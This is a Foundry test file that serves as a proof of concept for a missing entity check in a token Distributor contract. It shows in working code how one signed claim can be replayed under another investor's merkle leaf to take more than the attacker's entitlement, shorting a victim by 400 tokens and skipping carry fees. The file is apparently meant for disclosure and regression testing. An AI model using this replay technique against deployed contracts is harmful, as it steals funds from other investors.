// SPDX-License-Identifier: GPL-3.0-only
pragma solidity ^0.8.23;

import {Test} from "forge-std/Test.sol";
import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";

import {Distributor} from "echo/unlock/v1/Distributor.sol";
import {Claimer, ClaimData, Price, ClaimDataLib, CarryWithdrawer} from "echo/unlock/v1/Types.sol";
import {UnlockerLib} from "echo/unlock/v1/UnlockerLib.sol";
import {Merkle} from "echo/Merkle.sol";
import {IGenericRegistry} from "echo/interfaces/IGenericRegistry.sol";
import {StubGenericRegistry} from "echo/StubGenericRegistry.sol";

/// @notice Minimal ERC20 for the harness (the token is not under test).
contract MockERC20 is IERC20 {
    string public name = "Mock";
    string public symbol = "MOCK";
    uint8 public decimals = 18;
    uint256 public totalSupply;
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    function mint(address to, uint256 amount) external {
        totalSupply += amount;
        balanceOf[to] += amount;
        emit Transfer(address(0), to, amount);
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        _move(msg.sender, to, amount);
        return true;
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        emit Approval(msg.sender, spender, amount);
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        uint256 allowed = allowance[from][msg.sender];
        require(allowed >= amount, "allowance");
        if (allowed != type(uint256).max) allowance[from][msg.sender] = allowed - amount;
        _move(from, to, amount);
        return true;
    }

    function _move(address from, address to, uint256 amount) internal {
        require(to != address(0), "zero to");
        require(balanceOf[from] >= amount, "balance");
        balanceOf[from] -= amount;
        balanceOf[to] += amount;
        emit Transfer(from, to, amount);
    }
}

/// @notice PoC: Distributor._release never checks user.entityUUID == claimData.entityUUID.
///
/// Entitlement is computed from the merkle leaf (user.distributionShares /
/// user.amountInvestedUSDC / user.notChargedCarry) while the debit lands on
/// claimData.entityUUID. An investor holding two entities in one distribution
/// (large A, small B) replays ONE platform-signed ClaimData for B together
/// with A's leaf. Each replay is checked against A's entitlement but debits
/// B, so B's debit counter reaches A's entitlement while A's own counter
/// stays at zero. The attacker then claims A's entitlement a second time
/// through the honest path. Total extraction exceeds the attacker's combined
/// entitlement; the difference comes out of the other investors' shares and
/// the last honest claimer cannot be paid in full.
///
/// Setup: 10,000 tokens funded. Shares: A = 450, B = 50, C (victim) = 9,500.
/// Honest entitlements: A 450, B 50, C 9,500. Attacker controls A and B
/// (combined honest entitlement 500) and extracts 900. Victim C loses 400.
contract DistributorLeafMismatchTest is Test {
    MockERC20 internal token;
    Distributor internal distributor;
    StubGenericRegistry internal registry;

    uint256 internal platformPk = 0xA11CE;
    uint256 internal aPk = 0xB0B1;
    uint256 internal bPk = 0xB0B2;
    uint256 internal cPk = 0xC0FFEE;

    address internal platformSigner;
    address internal attacker; // receiver for both attacker entities

    bytes16 internal distUUID = bytes16(uint128(0xD157));
    bytes16 internal entityA = bytes16(uint128(0xAAAA));
    bytes16 internal entityB = bytes16(uint128(0xBBBB));
    bytes16 internal entityC = bytes16(uint128(0xCCCC));

    Claimer internal claimerA;
    Claimer internal claimerB;
    Claimer internal claimerC;
    bytes32[] internal proofA;
    bytes32[] internal proofB;
    bytes32[] internal proofC;

    uint256 internal constant FUNDED = 10_000;

    function _clone(address impl) internal returns (address instance) {
        // EIP-1167 minimal proxy creation code, written out in full.
        bytes memory creation = abi.encodePacked(
            hex"3d602d80600a3d3981f3363d3d373d3d3d363d73",
            impl,
            hex"5af43d82803e903d91602b57fd5bf3"
        );
        assembly {
            instance := create(0, add(creation, 0x20), mload(creation))
        }
        require(instance != address(0), "clone failed");
    }

    function setUp() public {
        platformSigner = vm.addr(platformPk);
        attacker = makeAddr("attacker");

        claimerA = Claimer({
            entityUUID: entityA,
            signer: vm.addr(aPk),
            amountInvestedUSDC: 450,
            distributionShares: 450,
            notChargedCarry: false
        });
        claimerB = Claimer({
            entityUUID: entityB,
            signer: vm.addr(bPk),
            amountInvestedUSDC: 50,
            distributionShares: 50,
            notChargedCarry: false
        });
        claimerC = Claimer({
            entityUUID: entityC,
            signer: vm.addr(cPk),
            amountInvestedUSDC: 9500,
            distributionShares: 9500,
            notChargedCarry: false
        });

        Claimer[] memory claimers = new Claimer[](3);
        claimers[0] = claimerA;
        claimers[1] = claimerB;
        claimers[2] = claimerC;

        bytes32[] memory leaves = new bytes32[](3);
        for (uint256 i = 0; i < 3; i++) {
            leaves[i] = Merkle.hashLeaf(abi.encode(claimers[i]));
        }
        bytes32[] memory leavesForRoot = new bytes32[](3);
        for (uint256 i = 0; i < 3; i++) leavesForRoot[i] = leaves[i];
        bytes32 root = Merkle.computeRootInPlace(leavesForRoot);

        Merkle.Tree memory tree = Merkle.newTree(leaves);
        require(Merkle.root(tree) == root, "root mismatch");
        proofA = Merkle.proof(tree, 0);
        proofB = Merkle.proof(tree, 1);
        proofC = Merkle.proof(tree, 2);

        token = new MockERC20();
        registry = new StubGenericRegistry();
        Distributor impl = new Distributor();
        distributor = Distributor(_clone(address(impl)));

        distributor.initialize(
            Distributor.Init({
                token: IERC20(address(token)),
                tokenDistributionUUID: distUUID,
                unlocker: UnlockerLib.Unlocker({
                    unlocker: address(0),
                    releasableType: bytes6(0),
                    releaseType: bytes6(0)
                }),
                genericRegistry: IGenericRegistry(address(registry)),
                claimers: claimers,
                carryWithdrawers: new CarryWithdrawer[](0),
                adminIM: makeAddr("adminIM"),
                managerIM: makeAddr("managerIM"),
                adminENG: makeAddr("adminENG"),
                managerENG: makeAddr("managerENG"),
                platformSigner: platformSigner,
                platformSender: makeAddr("platformSender"),
                expectedClaimersRoot: root,
                platformCarryBPS: 1000 // 10% carry on profit above invested USDC
            })
        );

        token.mint(address(distributor), FUNDED);
    }

    function _sign(uint256 pk, ClaimData memory cd) internal view returns (bytes memory) {
        bytes32 digest = ClaimDataLib.digestTypedData(cd, distributor.domainSeparator());
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        return abi.encodePacked(r, s, v);
    }

    function _claimData(bytes16 entity, address receiver, uint256 amount, Price memory price)
        internal
        view
        returns (ClaimData memory)
    {
        return ClaimData({
            tokenDistributionUUID: distUUID,
            entityUUID: entity,
            receiver: receiver,
            amount: amount,
            price: price,
            expiresAt: block.timestamp + 1 days
        });
    }

    function _claimed(bytes16 entity) internal view returns (uint256) {
        bytes16[] memory ids = new bytes16[](1);
        ids[0] = entity;
        return distributor.claimed(ids)[0];
    }

    /// @notice Main exploit: one platform signature for B (50 tokens, B's full
    /// entitlement) is replayed 9 times with A's leaf, then A claims honestly.
    function test_LeafEntityMismatchStealsFromOtherInvestors() public {
        Price memory price = Price({tokenPriceUSDCNumerator: 1, tokenPriceUSDCDenominator: 1});

        // The platform signs exactly one claim for B: 50 tokens (B's full
        // entitlement), receiver = attacker's address.
        ClaimData memory cdB = _claimData(entityB, attacker, 50, price);
        bytes memory platformSigB = _sign(platformPk, cdB);
        // The user signature is checked against the leaf signer (A), so A
        // signs the same digest once. Both signatures are reused verbatim.
        bytes memory userSigA = _sign(aPk, cdB);

        // 9 replays: each checks claimable = 450 (A shares) - claimed[B],
        // debits B by 50, pays the attacker 50 (carry 0: A's invested 450
        // covers the USDC amount, so no carry is charged on stolen funds).
        for (uint256 i = 0; i < 9; i++) {
            distributor.claim(cdB, userSigA, platformSigB, claimerA, proofA, false);
        }

        assertEq(token.balanceOf(attacker), 450, "attacker got A entitlement via B debit");
        assertEq(_claimed(entityB), 450, "B debited 450 against a 50 entitlement");
        assertEq(_claimed(entityA), 0, "A counter untouched");

        // A now claims its own entitlement through the honest path.
        ClaimData memory cdA = _claimData(entityA, attacker, 450, price);
        distributor.claim(cdA, _sign(aPk, cdA), _sign(platformPk, cdA), claimerA, proofA, false);

        // Attacker total: 900. Combined honest entitlement: 500. Profit: 400.
        assertEq(token.balanceOf(attacker), 900, "attacker extracted 900 of 500 entitlement");
        assertEq(token.balanceOf(address(distributor)), 9100, "9100 left for C's 9500 entitlement");

        // Victim C tries to claim its full 9,500 entitlement: the transfer
        // reverts because only 9,100 remain.
        address victim = makeAddr("victim");
        ClaimData memory cdC = _claimData(entityC, victim, 9500, price);
        bytes memory userSigC = _sign(cPk, cdC);
        bytes memory platformSigC = _sign(platformPk, cdC);
        vm.expectRevert();
        distributor.claim(cdC, userSigC, platformSigC, claimerC, proofC, false);

        // C can only recover what is left: 9,100. Shortfall 400 == attacker profit.
        ClaimData memory cdC2 = _claimData(entityC, victim, 9100, price);
        distributor.claim(cdC2, _sign(cPk, cdC2), _sign(platformPk, cdC2), claimerC, proofC, false);
        assertEq(token.balanceOf(victim), 9100, "victim shorted exactly the attacker's profit");
        assertEq(token.balanceOf(address(distributor)), 0);
    }

    /// @notice Control: with matching leaves, everyone is paid in full and a
    /// replay of B's signature with B's own leaf reverts once B is exhausted.
    function test_HonestClaimsPayEveryoneInFull() public {
        Price memory price = Price({tokenPriceUSDCNumerator: 1, tokenPriceUSDCDenominator: 1});
        address victim = makeAddr("victim");

        ClaimData memory cdB = _claimData(entityB, attacker, 50, price);
        bytes memory platformSigB = _sign(platformPk, cdB);
        bytes memory userSigB = _sign(bPk, cdB);
        distributor.claim(cdB, userSigB, platformSigB, claimerB, proofB, false);
        assertEq(token.balanceOf(attacker), 50);

        // Replay with the correct leaf: claimable is now 0, so it reverts.
        vm.expectRevert();
        distributor.claim(cdB, userSigB, platformSigB, claimerB, proofB, false);

        ClaimData memory cdA = _claimData(entityA, attacker, 450, price);
        distributor.claim(cdA, _sign(aPk, cdA), _sign(platformPk, cdA), claimerA, proofA, false);

        ClaimData memory cdC = _claimData(entityC, victim, 9500, price);
        distributor.claim(cdC, _sign(cPk, cdC), _sign(platformPk, cdC), claimerC, proofC, false);

        assertEq(token.balanceOf(attacker), 500, "attacker gets exactly A+B entitlements");
        assertEq(token.balanceOf(victim), 9500, "victim paid in full");
        assertEq(token.balanceOf(address(distributor)), 0);
    }

    /// @notice The mismatch only helps when the leaf is larger than the
    /// debited entity: B's leaf cannot authorize A's 450 claim.
    function test_MismatchWithSmallerLeafReverts() public {
        Price memory price = Price({tokenPriceUSDCNumerator: 1, tokenPriceUSDCDenominator: 1});
        ClaimData memory cdA = _claimData(entityA, attacker, 450, price);
        bytes memory userSigB = _sign(bPk, cdA);
        bytes memory platformSig = _sign(platformPk, cdA);
        vm.expectRevert();
        distributor.claim(cdA, userSigB, platformSig, claimerB, proofB, false);
    }

    /// @notice Carry is also computed from the wrong entity. At price 2 USDC
    /// per token, B's honest 50-token claim pays 2 tokens of carry
    /// (profit 50 USDC, 10% = 5 USDC = 2 tokens after floor). The same claim
    /// with A's leaf pays 0 carry because A's invested amount (450) covers it.
    function test_CarryComputedFromWrongEntity() public {
        Price memory price = Price({tokenPriceUSDCNumerator: 2, tokenPriceUSDCDenominator: 1});

        ClaimData memory cdB = _claimData(entityB, attacker, 50, price);
        distributor.claim(cdB, _sign(aPk, cdB), _sign(platformPk, cdB), claimerA, proofA, false);
        assertEq(token.balanceOf(attacker), 50, "mismatched claim pays no carry");
        assertEq(distributor.totalCarryGenerated(), 0, "no carry generated on mismatched claim");
    }

    /// @notice Control for the carry test: B's honest claim at the same price
    /// does pay carry.
    function test_CarryHonestClaimPaysCarry() public {
        Price memory price = Price({tokenPriceUSDCNumerator: 2, tokenPriceUSDCDenominator: 1});

        ClaimData memory cdB = _claimData(entityB, attacker, 50, price);
        distributor.claim(cdB, _sign(bPk, cdB), _sign(platformPk, cdB), claimerB, proofB, false);
        assertEq(token.balanceOf(attacker), 48, "honest claim pays 2 tokens of carry");
        assertEq(distributor.totalCarryGenerated(), 2);
    }

    /// @notice Property: honest (leaf == entity) claims in any split never
    /// exceed the entity entitlement, and total claims never exceed funding.
    function testFuzz_HonestClaimsNeverExceedEntitlement(uint256 x, uint256 y) public {
        Price memory price = Price({tokenPriceUSDCNumerator: 1, tokenPriceUSDCDenominator: 1});
        uint256 first = bound(x, 1, 450);
        uint256 second = bound(y, 1, 450);

        ClaimData memory cd1 = _claimData(entityA, attacker, first, price);
        distributor.claim(cd1, _sign(aPk, cd1), _sign(platformPk, cd1), claimerA, proofA, false);

        ClaimData memory cd2 = _claimData(entityA, attacker, second, price);
        bytes memory userSig2 = _sign(aPk, cd2);
        bytes memory platformSig2 = _sign(platformPk, cd2);
        if (first + second <= 450) {
            distributor.claim(cd2, userSig2, platformSig2, claimerA, proofA, false);
            assertEq(_claimed(entityA), first + second);
        } else {
            vm.expectRevert();
            distributor.claim(cd2, userSig2, platformSig2, claimerA, proofA, false);
            assertEq(_claimed(entityA), first);
        }
        assertLe(_claimed(entityA), 450, "honest claims stay within entitlement");
        assertLe(distributor.totalClaimed(), FUNDED, "total claims stay within funding");
    }
}
